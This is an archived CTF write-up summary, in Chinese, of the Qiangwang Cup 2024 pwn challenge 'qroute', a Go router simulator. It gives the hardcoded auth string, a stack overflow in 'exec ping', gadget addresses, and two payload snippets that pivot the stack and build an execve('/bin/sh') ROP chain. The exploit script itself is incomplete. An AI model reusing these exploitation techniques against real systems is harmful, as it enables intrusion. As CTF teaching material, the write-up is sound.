---
赛事: 强网杯（第八届）
年份: 2024
阶段: 初赛（线上赛，2024-11-02 起，赛程 32 小时）
题目: qroute
方向: Pwn
来源: https://github.com/CTF-Archives/2024-qwbs8, https://xz.aliyun.com/news/15636
抓取时间: 2026-12-13
完整度: 摘要
---

# qroute（Pwn · 强网杯 2024 初赛）

## 题面

> 官方题面仅登记题目名与附件，未提供文字描述（README 原文为 None）。

## 分析

Go 写的路由器模拟程序（`qroute_…zip` 里的 `pwn`，1.9MB，静态链接）。攻击链：

1. 先过认证：`cert 4ceb539da109caf8eea7`（字符串直接写在二进制里）；
2. `configure` 之后可用各条命令；
3. 漏洞点在 `exec ping`：`strings_genSplit` 按 `.` 切分字符串，然后用一个 `for` 循环把切出来的段**逐个写进栈上的定长缓冲区**，没有做长度检查 ⇒ 可以覆盖返回地址。

**坑点**：`exec ping` 之前必须先 `set dns`，否则进不到那个 `for` 循环。

拿到溢栈后就是常规 ROP，但要注意 **Go 的函数调用约定**（参数走栈而非寄存器，`syscall` 用 `mov rdi, rbx; syscall` 之类的 gadget）。

## 偏移与 gadget

```
pop_rax_rbp  0x405368      pop_rbx      0x461dc1
pop_rcx      0x433347      pop_rbp      0x401030
bss          0x6102B0      sys_read     0x48DB60
leave_ret    0x4a721a      syscall(mov rdi,rbx; syscall) 0x4735A9
```

## 利用步骤

第一段（经 `set dns <payload> 1.1.1.1` 送入）：

```python
payload  = b"."*0x207                 # 填满 0x207 字节（按 '.' 切分会产生 0x208 段）
payload += p64(pop_rbp) + p64(bss)     # 栈迁移到 bss
payload += p64(pop_rcx) + p64(0x200)   # 读长度 0x200
payload += p64(pop_rbx) + p64(0x6102B0)
payload += p64(sys_read)               # read(0, bss, 0x200)
payload += p64(leave_ret)[:5]
```

第二段（经 `exec ping host <payload>` 送入，栈上放 ROP 链）：

```python
payload  = p64(0)
payload += p64(pop_rax_rbp) + p64(0x3b) + p64(0)   # rax = 59 (execve)
payload += p64(pop_rbx) + p64(bss + 0x100)         # rdi = "/bin/sh"
payload += p64(syscall)                            # mov rdi,rbx; syscall
payload += b"/bin/sh\x00"
```

## exp 骨架（xz_pwn 原始片段）

```
from pwnlib.util.packing import u64
from pwnlib.util.packing import u32
from pwnlib.util.packing import u16
from pwnlib.util.packing import u8
from pwnlib.util.packing import p64
from pwnlib.util.packing import p32
from pwnlib.util.packing import p16
from pwnlib.util.packing import p8
from pwn import *
from ctypes import *
from Crypto.Cipher import ARC4

context(os='linux', arch='amd64', log_level='debug')
p = process("/home/zp9080/PWN/route")
```


> 说明：xz_pwn 原文的 `qroute` 一节只贴了 exp 的 import 头与 `process(...)` 一行，完整脚本未公开。上面的 payload 结构与偏移来自同一篇题解正文的叙述与作者自述数值（见各 gadget 偏移）。

## flag

公开题解中未见 flag 明文。
